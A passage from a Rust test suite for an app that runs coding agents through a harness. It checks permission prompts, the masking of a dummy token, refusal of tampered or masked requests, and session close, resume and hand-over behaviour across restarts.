        assert_eq!((&shown.input, shown.masked, shown.deny_only), (&input, false, false), "{input}: the page sees what an allow runs");
        assert_eq!(rig.fx.core.runs_shown(&crate::domain::RunQuery::default()).await.unwrap().iter().find(|r| r.id == run.id).unwrap().permissions[0], shown, "the page's list");
        if let Some(secret) = kept_nowhere {
            for file in ["app.sqlite", "app.sqlite-wal"] {
                let bytes = std::fs::read(rig.fx.dir.join(file)).unwrap_or_default();
                assert!(!bytes.windows(secret.len()).any(|w| w == secret.as_bytes()), "{secret} in {file}");
            }
        }
        rig.svc.answer_permission(&run.id, &shown.id, Decision::Allow).await.unwrap();
        let done = until_state(&rig, &run, RunState::Done).await;
        assert_eq!(answers(&served, &done).await, [(shown.id, Decision::Allow, None)], "{input}");
    }
}

#[tokio::test]
async fn permission_a_request_whose_harness_copy_the_app_no_longer_holds_shows_its_masked_copy_and_can_only_be_denied() {
    let input = serde_json::json!({ "command": "GITHUB_TOKEN=abc123secretvalue npm test" });
    let served = Served::new(&permits("command", "Bash", &input), 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let id = until_state(&rig, &run, RunState::NeedsPermission).await.permissions[0].id.clone();
    rig.fx.core.forget_shown();
    let shown = rig.fx.core.shown(rig.get(&run).await).permissions[0].clone();
    assert!(shown.masked && shown.deny_only && !shown.input.to_string().contains("abc123secretvalue"));
    assert_eq!(refused(&rig, &run, &id, Decision::Allow).await, ONLY_DENY_MASKED);
}

#[tokio::test]
async fn permission_the_command_refuses_an_allow_of_a_masked_request_or_one_with_no_whole_input_whatever_its_flag_says() {
    let served = Served::new(PERMITS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let id = until_state(&rig, &run, RunState::NeedsPermission).await.permissions[0].id.clone();
    let marks = format!("echo e{}", "\u{301}\u{302}\u{303}");
    let cases = [
        (None, true, PermissionKind::Command, ONLY_DENY_MASKED),
        (Some(serde_json::Value::Null), false, PermissionKind::Command, ONLY_DENY_KIND),
        (Some(serde_json::json!("git com")), false, PermissionKind::Command, ONLY_DENY_CUT),
        (Some(serde_json::json!({ "command": "sleep 1", "timeout": 9_007_199_254_740_993_u64 })), false, PermissionKind::Command, ONLY_DENY_INEXACT),
        (Some(serde_json::json!({ "amount": 1.234_567_890_123_456_8e29 })), false, PermissionKind::Command, ONLY_DENY_INEXACT),
        (Some(serde_json::json!({ "command": marks })), false, PermissionKind::Command, ONLY_DENY_MARKS),
        (Some(serde_json::json!({ "command": "ls" })), false, PermissionKind::Other, ONLY_DENY_KIND),
    ];
    let held = rig.fx.core.shown(rig.get(&run).await).permissions[0].clone();
    for (input, masked, kind, why) in cases {
        let tamper = |open: &mut crate::domain::PermissionRequest| {
            (open.masked, open.deny_only, open.kind) = (masked, false, kind);
            if let Some(input) = input.clone() {
                open.input = input;
            }
        };
        // Once in the harness's copy the app holds, which the command judges; once in the stored copy, with none held.
        let mut copy = held.clone();
        tamper(&mut copy);
        rig.fx.core.keep_shown(&run.id, copy);
        assert_eq!(refused(&rig, &run, &id, Decision::Allow).await, why, "{kind:?}, held");
        rig.fx.core.forget_shown();
        rig.set(&run, |run| tamper(&mut run.permissions[0])).await;
        assert_eq!(refused(&rig, &run, &id, Decision::Allow).await, why, "{kind:?}, stored");
    }
    assert!(answers(&served, &run).await.is_empty(), "none reached the harness");
    rig.svc.answer_permission(&run.id, &id, Decision::Deny).await.unwrap();
    until_state(&rig, &run, RunState::Done).await;
}

#[tokio::test]
async fn a_message_to_a_cut_run_whose_follow_fails_after_the_resume_is_still_sent_and_nothing_is_put_back() {
    for failing in [1, 2] {
        message_with_failing_follows(failing).await;
    }
}

async fn message_with_failing_follows(failing: usize) {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    // The resume's follow, then the one after the message: neither may cost the message.
    rig.svc.harness.as_ref().unwrap().link.fail_follows(failing);
    let (_, delivery) = rig.svc.message_agent(&run.id, "Go on with the build.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed, "the harness took the resume");
    assert!(rig.fx.core.session_run(&session).await.unwrap().unwrap().1.cut.is_none(), "the old cut is not put back");
    let sent = tokio::time::timeout(WAIT, async {
        while !prompted(&served, &session, &from_you("Go on with the build.")).await {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
    });
    sent.await.expect("the message reached the agent");
    if failing == 1 {
        until_detail(&rig, &run, "Back on the build.").await;
    }
}

#[tokio::test]
async fn pips_message_to_a_cut_run_is_refused_when_you_paused_its_workstream_while_it_waited() {
    use crate::domain::workstream::PauseReason;
    let mut served = Served::new(BUILDS_ON, 4);
    let rig = on_harness(&served).await;
    let (run, ws) = rig.launched_in_workstream(1).await;
    until_detail(&rig, &run, "Starting a long build.").await;
    let session = rig.get(&run).await.harness_session.unwrap();
    served.shut_down().await;
    served.serve_again(4).await;
    until_detail(&rig, &run, crate::runs::consumer::CUT).await;
    let rig = Arc::new(rig);
    let held = rig.svc.launching.clone().lock_owned().await;
    let messaging = tokio::spawn({
        let (rig, id) = (rig.clone(), run.id.clone());
        async move { rig.svc.message_agent(&id, "Use the brand blue.", crate::domain::Actor::Pip).await }
    });
    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    rig.fx.core.pause_workstream(&rig.fx.scope, &ws, PauseReason::Person, crate::domain::Actor::Person).await.unwrap();
    drop(held);
    let refused = messaging.await.unwrap().unwrap_err().to_string();
    assert!(refused.contains("is paused"), "{refused}");
    assert_eq!(rig.get(&run).await.state, RunState::Stopped, "not resumed");
    assert!(!prompted(&served, &session, "Use the brand blue.").await);
}

#[tokio::test]
async fn a_finished_run_whose_harness_went_without_a_shutdown_stays_done_and_is_not_carried_on() {
    let mut served = Served::new(FINISHES, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    let session = rig.get(&run).await.harness_session.unwrap();
    let (_, before) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    served.shut_down().await;
    // Read, so no push of the old connection lands after the rewind below.
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the close was read");
    // What the next harness writes for a session idle between turns when its harness was killed: an agent stopped,
    // and a close as `harness_went`, in place of the shutdown's close. The app reads it once it reconnects.
    let raw = rusqlite::Connection::open(served.dir.join("harness.sqlite")).unwrap();
    let closed: i64 = raw.query_row("SELECT seq FROM events WHERE session = ?1 AND type = 'closed'", [&session], |row| row.get(0)).unwrap();
    raw.execute("UPDATE events SET type = 'failed', payload = '{\"type\":\"failed\",\"kind\":\"agent_stopped\",\"reason\":\"the harness that ran this agent went, and the next one stopped it\"}' WHERE session = ?1 AND seq = ?2", rusqlite::params![&session, closed]).unwrap();
    drop(raw);
    let store = harness::store::Store::open(&served.dir).unwrap();
    store.append(&session, &Body::Closed { by: harness::event::ClosedBy::HarnessWent }, harness::store::now_ms()).unwrap();
    drop(store);
    rig.fx.core.apply_session(&session, move |_, f| {
        *f = before;
        Vec::new()
    }).await.unwrap();
    let told = rig.notices.0.lock().unwrap().len();
    served.serve_again(4).await;
    rig.svc.carry_on_after_restart().await;
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    assert!(follow.closed && follow.cut.is_none() && follow.seq as i64 == closed + 1, "the new end was read, and it cut nothing: {follow:?}");
    let after = rig.get(&run).await;
    assert_eq!((after.state, after.error), (RunState::Done, None), "a finished run stays done");
    let rows: Vec<String> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().map(|e| e.text).collect();
    assert!(!rows.iter().any(|text| text.contains("arried on") || text == crate::runs::consumer::CUT), "{rows:?}");
    assert!(!prompted(&served, &session, CARRY_ON).await);
    assert_eq!(rig.notices.0.lock().unwrap().len(), told, "Pip is told nothing new");
}

/// A turn that finishes, and an agent that then ends by a signal the harness did not send, as a logout's.
const FINISHES_THEN_IS_SIGNALLED: &str = r#"{"prompt": null}
{"say": "Looking at the cart."}
{"end": "done"}
{"fail": "claude exited, ended by signal 15"}
{"prompt": null}"#;

#[tokio::test]
async fn a_finished_runs_agent_ended_between_turns_leaves_it_done_and_pip_is_not_told_again() {
    let served = Served::new(FINISHES_THEN_IS_SIGNALLED, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.run_events(&run.id).await.unwrap().iter().any(|e| e.text == "claude exited, ended by signal 15") {
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the agent's end is on the timeline");
    let after = rig.get(&run).await;
    assert_eq!((after.state, after.error), (RunState::Done, None));
    let told: Vec<crate::runs::tracker::Attention> = rig.notices.0.lock().unwrap().iter().filter(|(id, ..)| *id == run.id).map(|(_, why, _)| *why).collect();
    assert_eq!(told, [crate::runs::tracker::Attention::Done], "told once that it was done, and nothing of the agent's end");
}

#[tokio::test]
async fn a_message_wakes_a_finished_run_whose_session_a_restart_closed_and_the_agent_gets_it() {
    let mut served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    until_state(&rig, &run, RunState::Done).await;
    let session = rig.get(&run).await.harness_session.unwrap();
    served.shut_down().await;
    served.serve_again(4).await;
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed {
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the restart's close was read");
    assert_eq!(rig.get(&run).await.state, RunState::Done, "a restart leaves a finished run done");
    // One you stopped, or cleaned up, takes no message.
    for stopped in [true, false] {
        let before = rig.get(&run).await;
        rig.fx.core.apply_session(&session, move |run, f| {
            if stopped {
                f.ended = true;
            } else {
                run.worktree_removed_at = Some(chrono::Utc::now());
            }
            Vec::new()
        }).await.unwrap();
        let refused = rig.svc.message_agent(&run.id, "Go on.", crate::domain::Actor::Person).await.unwrap_err().to_string();
        assert!(refused.contains("takes no message"), "stopped {stopped}: {refused}");
        rig.fx.core.apply_session(&session, move |run, f| {
            f.ended = false;
            run.worktree_removed_at = before.worktree_removed_at;
            Vec::new()
        }).await.unwrap();
    }
    let (_, delivery) = rig.svc.message_agent(&run.id, "Make it darker.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_detail(&rig, &run, "Back again.").await;
    assert!(prompted(&served, &session, &from_you("Make it darker.")).await, "the agent got the message");
    assert!(!prompted(&served, &session, CARRY_ON).await, "as itself, not a carry on");
}

/// The run once the app read the close of its session at rest.
async fn until_rested(rig: &Rig, session: &str) -> crate::domain::SessionFollow {
    let mut applied = rig.svc.harness.as_ref().unwrap().link.applied();
    tokio::time::timeout(WAIT, async {
        loop {
            let (_, follow) = rig.fx.core.session_run(session).await.unwrap().unwrap();
            if follow.closed {
                return follow;
            }
            applied.changed().await.unwrap();
        }
    })
    .await
    .expect("the finished run's session closed at rest")
}

/// The ways session `session` closed, as the harness recorded them.
async fn closes(served: &Served, session: &str) -> Vec<harness::event::ClosedBy> {
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.to_owned(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    events.into_iter().filter_map(|e| match e.body {
        Body::Closed { by } => Some(by),
        _ => None,
    }).collect()
}

#[tokio::test]
async fn a_finished_runs_idle_session_closes_so_its_agent_ends_and_a_message_then_resumes_it() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    let follow = until_rested(&rig, &session).await;
    assert!(follow.rested && !follow.ended && !follow.stop_asked, "closed at rest, not stopped: {follow:?}");
    let row = sessions(&served).await.into_iter().find(|row| row["id"] == session.as_str()).unwrap();
    assert_eq!((row["running"].as_bool(), row["cleaned"].as_bool()), (Some(false), Some(false)), "its agent is gone and the session is kept to resume");
    assert_eq!(closes(&served, &session).await, [harness::event::ClosedBy::Stop]);
    let after = rig.get(&run).await;
    assert_eq!((after.state, after.error), (RunState::Done, None), "it still reads done");
    let rows: Vec<String> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().map(|e| e.text).collect();
    assert!(!rows.iter().any(|text| text == "Stopped"), "{rows:?}");
    let told: Vec<crate::runs::tracker::Attention> = rig.notices.0.lock().unwrap().iter().filter(|(id, ..)| *id == run.id).map(|(_, why, _)| *why).collect();
    assert_eq!(told, [crate::runs::tracker::Attention::Done], "Pip hears nothing of the close");
    let (_, delivery) = rig.svc.message_agent(&run.id, "Make it darker.", crate::domain::Actor::Pip).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_detail(&rig, &run, "Back again.").await;
    assert!(prompted(&served, &session, &from_pip("Make it darker.")).await, "the same session got the message");
    assert_eq!(rig.get(&run).await.harness_session.as_deref(), Some(session.as_str()));
}

/// A turn that fails, as on a usage limit, with no `turn_ended`, and one more once resumed.
const FAILS_THEN_WORKS: &str = r#"{"prompt": null}
{"say": "Looking at the cart."}
{"fail": "You've hit your usage limit"}
{"prompt": null}
{"say": "Back again."}
{"end": "done"}
{"prompt": null}"#;

#[tokio::test]
async fn a_failed_runs_idle_session_closes_too_and_a_message_resumes_it_the_same_way() {
    let served = Served::new(FAILS_THEN_WORKS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Failed).await.harness_session.unwrap();
    let follow = until_rested(&rig, &session).await;
    assert!(follow.rested && !follow.ended, "{follow:?}");
    let row = sessions(&served).await.into_iter().find(|row| row["id"] == session.as_str()).unwrap();
    assert_eq!(row["running"].as_bool(), Some(false), "its agent is gone, and its turn's slot with it");
    assert_eq!(rig.get(&run).await.state, RunState::Failed, "it still reads failed");
    let (_, delivery) = rig.svc.message_agent(&run.id, "Try again.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    let done = until_state(&rig, &run, RunState::Done).await;
    assert_eq!((done.last_detail.as_deref(), done.error), (Some("Back again."), None));
    assert!(prompted(&served, &session, &from_you("Try again.")).await);
}

#[tokio::test]
async fn a_run_a_usage_limit_failed_that_was_closed_at_rest_is_resumed_once_by_a_message() {
    let served = Served::new(FAILS_THEN_WORKS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Failed).await.harness_session.unwrap();
    until_rested(&rig, &session).await;
    // Both ways a closed failed run resumes hold for it: closed at rest, and failed on a usage limit.
    rig.fx.core.apply_session(&session, |run, _| {
        run.failure = Some(crate::domain::RunFailure::UsageLimit { resets_at: None });
        Vec::new()
    }).await.unwrap();
    let (_, delivery) = rig.svc.message_agent(&run.id, LIMIT_CARRY_ON, crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_state(&rig, &run, RunState::Done).await;
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.clone(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    let resumes = events.iter().filter(|e| matches!(e.body, Body::Started { resumed: true, .. })).count();
    let sent = events.iter().filter(|e| e.body == Body::Prompted { text: from_you(LIMIT_CARRY_ON) }).count();
    assert_eq!((resumes, sent), (1, 1), "one resume, with the message once");
}

#[tokio::test]
async fn a_close_at_rest_whose_answer_was_lost_after_the_harness_took_it_still_lets_a_message_resume_a_failed_run() {
    let served = Served::new(FAILS_THEN_WORKS, 4);
    let rig = on_harness(&served).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.lose_next_close_reply();
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Failed).await.harness_session.unwrap();
    let follow = until_rested(&rig, &session).await;
    assert!(follow.rested && !follow.ended, "the close may have been taken, so it stays marked as one at rest: {follow:?}");
    assert_eq!(closes(&served, &session).await, [harness::event::ClosedBy::Stop], "the harness took the close once");
    let (_, delivery) = rig.svc.message_agent(&run.id, "Try again.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    let done = until_state(&rig, &run, RunState::Done).await;
    assert_eq!((done.last_detail.as_deref(), done.error), (Some("Back again."), None));
    assert!(prompted(&served, &session, &from_you("Try again.")).await);
}

/// A turn that ends while a dev server it started runs on, which never ends.
const DEV_SERVER_RUNS_ON: &str = r#"{"prompt": null}
{"background_command": true}
{"say": "The dev server runs."}
{"end": "done"}
{"sleep": 600000}
{"prompt": null}"#;

#[tokio::test]
async fn a_finished_run_whose_background_work_still_runs_keeps_its_session_open() {
    let served = Served::new(DEV_SERVER_RUNS_ON, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    tokio::time::sleep(crate::runs::consumer::REST_AFTER * 3).await;
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    assert!(!follow.closed && !follow.rested, "{follow:?}");
    let row = sessions(&served).await.into_iter().find(|row| row["id"] == session.as_str()).unwrap();
    assert_eq!(row["running"].as_bool(), Some(true), "the close would end the dev server");
    assert!(closes(&served, &session).await.is_empty());
}

#[tokio::test]
async fn once_background_work_ends_with_no_turn_after_it_the_session_rests_longer_before_its_close() {
    let served = Served::new(BACKGROUND_ENDS_WITH_NO_TURN, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    tokio::time::timeout(WAIT, async {
        while rig.fx.core.run(&run.id).await.unwrap().unwrap().background_held.is_some() {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
    })
    .await
    .expect("the hold ends once the settle passes with no turn");
    tokio::time::sleep(crate::runs::consumer::REST_AFTER * 3).await;
    assert!(crate::runs::consumer::REST_AFTER * 3 < crate::runs::consumer::REST_AFTER_BACKGROUND);
    assert!(!rig.fx.core.session_run(&session).await.unwrap().unwrap().1.closed, "Claude may still start its turn on the task's notification");
    assert!(closes(&served, &session).await.is_empty());
}

/// A first turn that finishes at once, and a second that holds its slot until the test answers its request.
const SECOND_TURN_ASKS: &str = r#"{"prompt": null}
{"say": "First."}
{"end": "done"}
{"prompt": null}
{"say": "On it."}
{"permission": {"kind": "command", "tool": "Bash", "input": {"command": "npm run build"}}}
{"say": "Back again."}
{"end": "done"}
{"prompt": null}"#;

/// Allows the one request `run` waits on, once it asks.
async fn allow_its_request(rig: &Rig, run: &Run) {
    let asking = until_state(rig, run, RunState::NeedsPermission).await;
    let [open] = asking.permissions.as_slice() else { panic!("one open request: {:?}", asking.permissions) };
    rig.svc.answer_permission(&run.id, &open.id, Decision::Allow).await.unwrap();
}

#[tokio::test]
async fn a_message_to_a_finished_run_that_waits_for_a_turn_slot_is_not_dropped_by_a_close_at_rest() {
    let served = Served::new(SECOND_TURN_ASKS, 1);
    let rig = on_harness(&served).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    // Both finished runs stay open while the slot is taken; from the message on, a close at rest would come at once.
    link.rest_after(Some(std::time::Duration::from_secs(60)));
    let waits = rig.launched(1).await;
    let session = until_state(&rig, &waits, RunState::Done).await.harness_session.unwrap();
    let holds = rig.launched(2).await;
    until_state(&rig, &holds, RunState::Done).await;
    rig.svc.message_agent(&holds.id, "Take a while.", crate::domain::Actor::Person).await.unwrap();
    // Its turn holds the one slot until its request is answered below.
    until_state(&rig, &holds, RunState::NeedsPermission).await;
    link.rest_after(Some(std::time::Duration::from_millis(200)));
    let (_, delivery) = rig.svc.message_agent(&waits.id, "Make it darker.", crate::domain::Actor::Pip).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Queued);
    until_detail(&rig, &waits, crate::runs::consumer::SLOT_WAIT).await;
    tokio::time::sleep(std::time::Duration::from_secs(1)).await;
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    assert!(!follow.closed && !follow.rested && follow.prompt_waits, "its message waits for the slot: {follow:?}");
    assert!(closes(&served, &session).await.is_empty());
    assert_eq!(rig.get(&holds).await.state, RunState::NeedsPermission, "the slot is still taken");
    allow_its_request(&rig, &holds).await;
    allow_its_request(&rig, &waits).await;
    until_detail(&rig, &waits, "Back again.").await;
    assert!(prompted(&served, &session, &from_pip("Make it darker.")).await, "the message ran once the slot freed");
}

#[tokio::test]
async fn a_close_asked_for_from_the_apps_copy_before_it_read_a_messages_turn_leaves_the_turn_running() {
    let served = Served::new(SECOND_TURN_ASKS, 4);
    let rig = on_harness(&served).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.rest_after(None);
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    let (_, idle) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    let (_, delivery) = rig.svc.message_agent(&run.id, "Make it darker.", crate::domain::Actor::Person).await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Queued);
    // Its turn waits on this request until the close below has judged the session.
    let asking = until_state(&rig, &run, RunState::NeedsPermission).await;
    let request = asking.permissions[0].id.clone();
    // As the app reads it while its watch is held up: done and idle, none of the message's events applied yet.
    rig.fx.core.apply_session(&session, move |run, follow| {
        *follow = idle;
        run.state = RunState::Done;
        run.permissions.clear();
        Vec::new()
    }).await.unwrap();
    let mut checks = link.rest_checks();
    let before = *checks.borrow_and_update();
    link.rest_after(Some(std::time::Duration::from_millis(200)));
    link.rest_again(&session).await;
    tokio::time::timeout(WAIT, checks.wait_for(|checks| *checks > before)).await.expect("the close compared the app's copy with the harness").unwrap();
    assert!(closes(&served, &session).await.is_empty(), "the harness holds events the app has not read, so nothing is closed");
    let row = sessions(&served).await.into_iter().find(|row| row["id"] == session.as_str()).unwrap();
    assert_eq!(row["running"].as_bool(), Some(true));
    served.client().await.call(Op::Answer { session: session.clone(), request, decision: Decision::Allow, message: None }).await.unwrap();
    until_detail(&rig, &run, "Back again.").await;
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.clone(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    assert!(events.iter().filter(|e| matches!(e.body, Body::TurnEnded { how: harness::event::TurnEnd::Done })).count() == 2, "the message's turn ran to its end");
}

/// A first turn that finishes, an agent that exits by itself a moment later, and a second turn, once resumed, that
/// takes a while.
const FINISHES_THEN_EXITS: &str = r#"{"prompt": null}
{"say": "First."}
{"end": "done"}
{"sleep": 1500}
{"exit": 0}
{"prompt": null}
{"say": "On it."}
{"sleep": 1500}
{"say": "Back again."}
{"end": "done"}
{"prompt": null}"#;

#[tokio::test]
async fn a_message_that_resumes_a_session_whose_agent_exited_while_its_close_at_rest_was_under_way_waits_for_that_close() {
    let served = Served::new(FINISHES_THEN_EXITS, 4);
    let rig = Arc::new(on_harness(&served).await);
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.rest_after(Some(std::time::Duration::from_millis(200)));
    // The close finds the agent idle and marks it, then waits before it sends Close.
    link.hold_close_sends(true);
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    tokio::time::timeout(WAIT, async {
        while !rig.fx.core.session_run(&session).await.unwrap().unwrap().1.rested {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
    })
    .await
    .expect("the close marked the session");
    // Meanwhile its agent exits by itself.
    until_rested(&rig, &session).await;
    assert_eq!(closes(&served, &session).await, [harness::event::ClosedBy::Agent]);
    let messaging = tokio::spawn({
        let (rig, id) = (rig.clone(), run.id.clone());
        async move { rig.svc.message_agent(&id, "Make it darker.", crate::domain::Actor::Person).await }
    });
    tokio::time::sleep(std::time::Duration::from_millis(500)).await;
    assert!(!messaging.is_finished(), "the resume waits for the close under way");
    link.hold_close_sends(false);
    let (_, delivery) = messaging.await.unwrap().unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_detail(&rig, &run, "Back again.").await;
    let mut client = served.client().await;
    let events: Vec<Event> = serde_json::from_value(client.call(Op::Events { session: session.clone(), after: 0 }).await.unwrap()["events"].clone()).unwrap();
    let resumed = events.iter().position(|e| matches!(e.body, Body::Started { resumed: true, .. })).expect("resumed");
    let finished = events.iter().rposition(|e| matches!(e.body, Body::TurnEnded { how: harness::event::TurnEnd::Done })).expect("its turn ended");
    assert!(resumed < finished, "the resumed turn ran to its end");
    assert!(!events[resumed..finished].iter().any(|e| matches!(e.body, Body::Closed { .. })), "the old close stopped nothing of the new start: {:?}", &events[resumed..]);
}

#[tokio::test]
async fn a_call_the_harness_refuses_while_a_close_at_rest_is_due_leaves_it_due() {
    let served = Served::new(FINISHES, 4);
    let rig = on_harness(&served).await;
    let link = &rig.svc.harness.as_ref().unwrap().link;
    link.rest_after(Some(std::time::Duration::from_millis(200)));
    // No close goes before the resume below has been refused.
    link.hold_closes(true);
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    // A resume of a session that still runs is refused, so nothing reached its agent.
    let refused = link.call(Op::Resume { session: session.clone(), carry_on: None, permissions: None }).await;
    assert!(refused.is_err(), "{refused:?}");
    assert!(closes(&served, &session).await.is_empty());
    link.hold_closes(false);
    let follow = until_rested(&rig, &session).await;
    assert!(follow.rested, "{follow:?}");
    assert_eq!(closes(&served, &session).await, [harness::event::ClosedBy::Stop]);
}

#[tokio::test]
async fn a_message_that_finds_the_session_closing_at_rest_resumes_it_once_the_close_comes() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = Arc::new(on_harness(&served).await);
    rig.svc.harness.as_ref().unwrap().link.rest_after(None);
    let run = rig.launched(1).await;
    let session = until_state(&rig, &run, RunState::Done).await.harness_session.unwrap();
    // As a close at rest leaves it: marked, the harness's close taken, and its `closed` not read yet.
    rig.fx.core.apply_session(&session, |_, follow| {
        follow.rested = true;
        Vec::new()
    }).await.unwrap();
    served.client().await.call(Op::Close { session: session.clone() }).await.unwrap();
    until_rested(&rig, &session).await;
    rig.fx.core.apply_session(&session, |_, follow| {
        follow.closed = false;
        Vec::new()
    }).await.unwrap();
    let reads_the_close = tokio::spawn({
        let (rig, session) = (rig.clone(), session.clone());
        async move {
            tokio::time::sleep(std::time::Duration::from_millis(300)).await;
            rig.fx.core.apply_session(&session, |_, follow| {
                follow.closed = true;
                Vec::new()
            }).await.unwrap();
        }
    });
    let (_, delivery) = rig.svc.message_agent(&run.id, "Make it darker.", crate::domain::Actor::Person).await.unwrap();
    reads_the_close.await.unwrap();
    assert_eq!(delivery, crate::runs::message::Delivery::Resumed);
    until_detail(&rig, &run, "Back again.").await;
    assert!(prompted(&served, &session, &from_you("Make it darker.")).await);
}

#[tokio::test]
async fn hand_over_refuses_a_message_until_resume_here_which_reopens_the_session_by_id() {
    let served = Served::new(TWO_TURNS, 4);
    let rig = on_harness(&served).await;
    let run = rig.launched(1).await;
    let done = until_state(&rig, &run, RunState::Done).await;
    let session = done.harness_session.clone().unwrap();
    rig.svc.attach(&run.id).await.unwrap();
    let handed = until_detail(&rig, &run, crate::runs::consumer::HANDED_OVER).await;
    assert!(handed.handed_over, "the run reads handed over");
    let refused = rig.svc.message_agent(&run.id, "Carry on.", crate::domain::Actor::Person).await.unwrap_err().to_string();
    assert_eq!(refused, crate::runs::message::HANDED_OVER_ASK, "a message waits for Resume here");
    let (_, follow) = rig.fx.core.session_run(&session).await.unwrap().unwrap();
    let provider = follow.provider_session.unwrap();
    let command = rig.svc.resume_command(&run.id).await.unwrap();
    assert!(command.starts_with(&format!("cd '{}' && ", handed.expected_worktree.display())) || command.starts_with(&format!("cd '{}' && ", handed.spec.clone_path.display())), "{command}");
    assert!(command.ends_with(&format!(" '--resume' '{provider}'")), "the provider's own resume, by id: {command}");
    assert!(!command.contains("mcp") && !command.contains("system-prompt"), "no tools and no guard: {command}");
    let back = rig.svc.take_back(&run.id).await.unwrap();
    assert!(!back.handed_over, "taken back");
    let resting = until_detail(&rig, &run, crate::runs::consumer::RESUMED_HERE).await;
    assert_eq!(resting.state, RunState::Done, "at rest for your message, not working");
    assert!(resting.resumed_here, "the run sheet asks for your message");
    assert!(sessions(&served).await.iter().any(|row| row["id"] == session.as_str() && row["running"] == true), "reopened by its id");
    assert_eq!(rig.svc.take_back(&run.id).await.unwrap_err().to_string(), NOT_HANDED_OVER);
    rig.svc.message_agent(&run.id, "Carry on.", crate::domain::Actor::Person).await.unwrap();
    let going = until_detail(&rig, &run, "Back again.").await;
    assert!(!going.resumed_here, "its turn started");
    assert!(prompted(&served, &session, &from_you("Carry on.")).await);
}

#[tokio::test]
async fn hand_over_of_a_cut_run_keeps_a_restart_from_carrying_it_on() {
    let mut served = Served::new(BUILDS_ON, 4);
    let (rig, run, session) = cut_by_a_shutdown(&mut served).await;
    rig.svc.attach(&run.id).await.unwrap();
    assert!(rig.get(&run).await.handed_over);
    served.shut_down().await;
    served.serve_again(4).await;
    rig.svc.carry_on_after_restart().await;
    let rows: Vec<String> = rig.fx.core.run_events(&run.id).await.unwrap().into_iter().map(|e| e.text).collect();
    assert!(!rows.iter().any(|text| text.contains("arried on after the harness restarted")), "neither carried on nor tried: {rows:?}");
    assert!(!prompted(&served, &session, CARRY_ON).await);
    assert!(rig.get(&run).await.handed_over, "Terminal still has it");
    rig.svc.take_back(&run.id).await.unwrap();
    let resting = until_detail(&rig, &run, crate::runs::consumer::RESUMED_HERE).await;
